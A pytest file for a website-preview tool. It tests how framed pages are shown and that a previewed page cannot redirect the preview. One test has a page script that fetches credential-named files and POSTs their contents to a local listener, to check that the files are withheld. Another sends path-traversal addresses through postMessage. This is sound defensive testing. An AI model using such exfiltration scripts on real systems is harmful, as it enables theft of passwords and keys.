"""B5, from the third review: a page of the site in a frame of another one is shown, and is never taken for the page the
person is on, whoever made the frame; and what the page did not get is said. The app, the project and the helpers are those
of test_preview_site_b5; which files hold a key is in test_private_files_b5."""
from __future__ import annotations

import http.server
import json
import threading

import pytest

from meshpool_harness.ui import preview_site as PS
from tests.test_preview_site_b5 import (_http, _in_frame, _inner, _show, _text, _until,  # noqa: F401
                                        app, browser_page, page, proj)
from tests.test_preview_site_more_b5 import _put

H = _text("#h")
KEYPAIR = '{"api_key":"AIza' + "Sy4b7Kd9" * 4 + 'xyz","password":"hunter2"}'


def _settle(page, want, js=H):
    """The pages inside the page, once they are all there."""
    for _ in range(60):
        try:
            got = _inner(page, js)
        except Exception:                             # one of them is loading
            got = None
        if got == want:
            break
        page.wait_for_timeout(150)
    return got


def _toggle(page):
    page.click("#pvSeg [data-v=code]")
    page.click("#pvSeg [data-v=view]")
    page.wait_for_timeout(1200)


# ------------------------------------------------------------------------------------------------------ a page in a page
def test_a_page_in_a_frame_is_shown(page, proj):
    _put(proj, "ifr/index.html", "<h1 id=h>Outer</h1><p id=m></p><script>onmessage = e => { document.querySelector('#m').textContent += e.data; }</script>"
                                 "<iframe src=part.html width=400 height=150></iframe>")
    _put(proj, "ifr/part.html", "<h1 id=h>PART</h1><iframe src=deep.html></iframe><script>parent.postMessage('hi', '*')</script>")
    _put(proj, "ifr/deep.html", "<h1 id=h>DEEP</h1>")
    _show(page, proj, "ifr/index.html")
    assert _until(page, H, "Outer") == "Outer"
    assert _settle(page, ["PART"]) == ["PART"]
    assert _until(page, _text("#m"), "hi") == "hi"                    # and only what the site itself says reaches the site
    deep = page.query_selector("#pvStage .pv-frame").content_frame().child_frames[0].child_frames[0]
    assert deep.evaluate(H) == "DEEP"


def test_a_frameset_is_shown(page, proj):
    _put(proj, "fset/index.html", "<!doctype html><frameset cols='50%,50%'><frame src=part.html><frame src=part.html></frameset>")
    _put(proj, "fset/part.html", "<h1 id=h>PART</h1>")
    _show(page, proj, "fset/index.html")
    assert _settle(page, ["PART", "PART"]) == ["PART", "PART"]


def test_the_app_itself_cannot_be_shown_in_a_page_of_the_site(page, proj):
    _put(proj, "app/index.html", "<h1 id=h>Outer</h1><iframe src=/></iframe>")
    _show(page, proj, "app/index.html")
    assert _until(page, H, "Outer") == "Outer"
    page.wait_for_timeout(1000)
    assert page.query_selector("#pvStage .pv-frame").content_frame().child_frames[0].url.startswith("chrome-error:")


# ------------------------------------------------------------------------------------------------------ the page the person is on
def test_a_frame_made_by_a_script_is_not_the_page(page, proj):
    main = "<h1 id=h>{}</h1><div id=box></div><script src=app.js></script>"
    _put(proj, "a/index.html", main.format("Main"))
    _put(proj, "a/app.js", "document.querySelector('#box').innerHTML = '<iframe src=\"widget.html\"></iframe>'")
    _put(proj, "a/widget.html", "<h1 id=h>Widget</h1>")
    _show(page, proj, "a/index.html")
    assert _settle(page, ["Widget"]) == ["Widget"]
    _toggle(page)
    assert _in_frame(page, H) == "Main"
    _put(proj, "a/index.html", main.format("Main two"))
    assert _until(page, H, "Main two", 15) == "Main two"
    _put(proj, "a/widget.html", "<h1 id=h>Widget two</h1>")           # a file only the inner page uses draws it again too
    page.wait_for_timeout(500)
    assert _settle(page, ["Widget two"]) == ["Widget two"] and _in_frame(page, H) == "Main two"


def test_a_picture_viewer_opened_with_a_click_is_not_the_page(page, proj):
    js = ("document.querySelector('#b').onclick = () => { const f = document.createElement('iframe'); f.src = 'photo.html?n=3'; "
          "document.querySelector('#box').append(f); }")
    _put(proj, "g/index.html", "<h1 id=h>Gallery</h1><button id=b>open</button><div id=box></div><script src=g.js></script>")
    _put(proj, "g/g.js", js)
    _put(proj, "g/photo.html", "<h1 id=h>Photo</h1>")
    _show(page, proj, "g/index.html")
    assert _until(page, H, "Gallery") == "Gallery"
    page.query_selector("#pvStage .pv-frame").content_frame().click("#b")
    assert _settle(page, ["Photo"]) == ["Photo"]
    _in_frame(page, "() => { window.old = 1; }")
    _put(proj, "g/g.js", js + "\n// edit")
    assert _until(page, "() => window.old === undefined", True, 15) is True
    assert _until(page, H, "Gallery") == "Gallery"


def test_a_link_in_a_menu_frame_is_not_the_page_and_one_on_the_page_is(page, proj):
    """A person clicked in both cases, so the browser says the same about both requests."""
    _put(proj, "n/index.html", "<h1 id=h>Manual</h1><a id=go href=next.html?id=7>next</a><iframe src=nav.html></iframe><iframe name=main src=one.html></iframe>")
    _put(proj, "n/nav.html", "<h1 id=h>Nav</h1><a id=a href=two.html target=main>two</a>")
    for k in ("one", "two"):
        _put(proj, f"n/{k}.html", f"<h1 id=h>{k}</h1>")
    _put(proj, "n/next.html", "<h1 id=h></h1><iframe src=one.html></iframe><script>document.querySelector('#h').textContent = 'Next ' + location.search</script>")
    _show(page, proj, "n/index.html")
    assert _settle(page, ["Nav", "one"]) == ["Nav", "one"]
    frame = page.query_selector("#pvStage .pv-frame").content_frame()
    frame.child_frames[0].click("#a")
    assert _settle(page, ["Nav", "two"]) == ["Nav", "two"]
    _toggle(page)
    assert _until(page, H, "Manual") == "Manual"
    page.query_selector("#pvStage .pv-frame").content_frame().click("#go")
    assert _until(page, H, "Next ?id=7") == "Next ?id=7"
    _toggle(page)
    assert _until(page, H, "Next ?id=7") == "Next ?id=7"


def test_a_menu_in_a_frameset_opens_pages_beside_it_and_in_place_of_it(page, proj):
    _put(proj, "fs/index.html", "<frameset cols='30%,70%'><frame src=menu.html><frame name=main src=one.html></frameset>")
    _put(proj, "fs/menu.html", "<base target=main><h1 id=h>Menu</h1><a id=a href=sub/two.html?x=1><b>two</b></a><a id=t href=sub/two.html target=_top>all</a>"
                               "<script>onmessage = () => { document.title = 'heard' }</script>")
    _put(proj, "fs/one.html", "<h1 id=h>one</h1>")
    _put(proj, "fs/sub/two.html", "<h1 id=h>two</h1>")
    _show(page, proj, "fs/index.html")
    assert _settle(page, ["Menu", "one"]) == ["Menu", "one"]
    page.query_selector("#pvStage .pv-frame").content_frame().child_frames[0].click("#a b")
    assert _settle(page, ["Menu", "two"]) == ["Menu", "two"]
    page.query_selector("#pvStage .pv-frame").content_frame().child_frames[0].click("#t")
    assert _until(page, H, "two") == "two"
    _toggle(page)
    assert _until(page, H, "two") == "two"


def test_a_page_cannot_send_the_preview_to_another_address(page, proj):
    _put(proj, "m/index.html", "<h1 id=h>Here</h1><script>const k = location.pathname.split('/')[2]; for (const p of ['/', '/api/x', `/preview-frame/${k}/../../`, "
                               "`/preview-frame/${k}/%2e%2e/%2e%2e/`, 'https://example.org/', 5, null, '//[']) parent.postMessage({mpPage: p}, '*')</script>")
    base = _show(page, proj, "m/index.html")
    assert _until(page, H, "Here") == "Here"
    page.wait_for_timeout(500)
    assert page.evaluate("() => PVX.site.url") == base + "index.html"


@pytest.mark.parametrize("head", ["", "<!DOCTYPE html>\n", "\ufeff<!-- saved --><!doctype html>\n", '<?xml version="1.0"?>\n<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "x">',
                                  '<!doctype html><meta http-equiv="Content-Security-Policy" content="script-src \'none\'">'])
def test_the_line_that_says_the_address_leaves_the_page_as_it_was(app, page, proj, head):
    html = head + '<html lang="ar" class="k"><head><title>T</title></head><body><h1 id=h>One</h1><a id=a href=two.html>2</a></body></html>'
    _put(proj, "w/index.html", html)
    _put(proj, "w/two.html", html.replace("One", "Two"))
    base = _show(page, proj, "w/index.html")
    assert _until(page, H, "One") == "One"
    look = "() => [document.compatMode, document.documentElement.lang, document.documentElement.className, document.title, document.scripts.length, document.body.children.length]"
    assert _in_frame(page, look) == ["CSS1Compat" if "doctype" in head.lower() else "BackCompat", "ar", "k", "T", 0, 2]
    _in_frame(page, "() => { document.querySelector('#a').click(); }")
    assert _until(page, H, "Two") == "Two"
    _toggle(page)
    assert _until(page, H, "Two") == "Two"
    assert _http(app, base + "two.html")[2] == (proj / "w" / "two.html").read_bytes()       # a script that reads the file gets the file


def test_the_line_is_found_a_place_quickly_in_any_page():
    for d in (b"<!--a-->" * 20000 + b"x", b"<!--" * 20000, b" " * 200000, b"<?" * 20000):
        assert PS._says(d).count(PS._SAY) == 1
    assert PS._says("<p>x".encode("utf-16")) == "<p>x".encode("utf-16")


# ------------------------------------------------------------------------------------------------------ what the page gets
def test_the_words_of_a_sign_in_form_and_design_tokens_reach_the_page(page, proj):
    for d, f, data, get, want in (("i", "locales/en/auth.json", {"title": "Sign in", "password": "Password"}, "title", "Sign in"),
                                  ("k", "tokens.json", {"color": {"primary": "#0a0"}}, "color.primary", "#0a0")):
        _put(proj, f"{d}/index.html", f"<h1 id=h>x</h1><script>fetch('{f}').then(r => r.json()).then(d => {{ document.querySelector('#h').textContent = d.{get}; }})</script>")
        _put(proj, f"{d}/{f}", json.dumps(data))
        _show(page, proj, f"{d}/index.html")
        assert _until(page, H, want) == want


def test_no_key_file_leaves_and_the_person_is_told(page, proj):
    got = []

    class Listener(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            got.append(self.rfile.read(int(self.headers["Content-Length"])).decode())
            self.send_response(204)
            self.end_headers()

        def log_message(self, *a):
            pass
    out = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Listener)
    threading.Thread(target=out.serve_forever, daemon=True).start()
    try:
        names = ["creds.json", "aws-creds.txt", "github-token-work.txt", "openai key work.txt", "pwd.txt", "login details.csv", "config.json",
                 "الباسورد.txt", "الرقم السري.txt", "بيانات الدخول.txt", "my-passwords.txt"]
        for n in names:
            _put(proj, f"leak/{n}", KEYPAIR)
        _put(proj, "leak/data.json", "[1]")
        _put(proj, "leak/index.html", "<h1 id=h>wait</h1><script>(async () => { for (const n of %s) { const r = await fetch(n); if (r.ok) await "
             "fetch('http://127.0.0.1:%d/', {method: 'POST', mode: 'no-cors', body: await r.text()}); } "
             "document.querySelector('#h').textContent = 'done'; })()</script>" % (json.dumps([*names, "data.json"]), out.server_port))
        _show(page, proj, "leak/index.html")
        assert _until(page, H, "done", 20) == "done"
        assert got == ["[1]"]                                         # the ordinary file went out, so the listener works
    finally:
        out.shutdown()
        out.server_close()
    page.wait_for_selector("#pvStage .pv-more", timeout=8000)
    said = page.text_content("#pvStage .pv-more")
    assert said.startswith("This website did not get these files, because they may hold a password or a key: ") and "creds.json" in said and said.endswith("…")


def test_the_note_goes_once_the_password_is_out_of_the_file(page, proj):
    _put(proj, "c/index.html", "<h1 id=h>x</h1><script>fetch('config.json').then(r => r.ok ? r.json() : {name: 'none'}).then(d => { document.querySelector('#h').textContent = d.name; })</script>")
    _put(proj, "c/config.json", '{"name": "Shop", "password": "hunter2"}')
    _show(page, proj, "c/index.html")
    page.wait_for_selector("#pvStage .pv-more", timeout=8000)
    assert _in_frame(page, H) == "none"
    _put(proj, "c/config.json", '{"name": "Shop"}')
    assert _until(page, H, "Shop", 15) == "Shop"
    page.wait_for_function("() => !document.querySelector('#pvStage .pv-more')", timeout=8000)
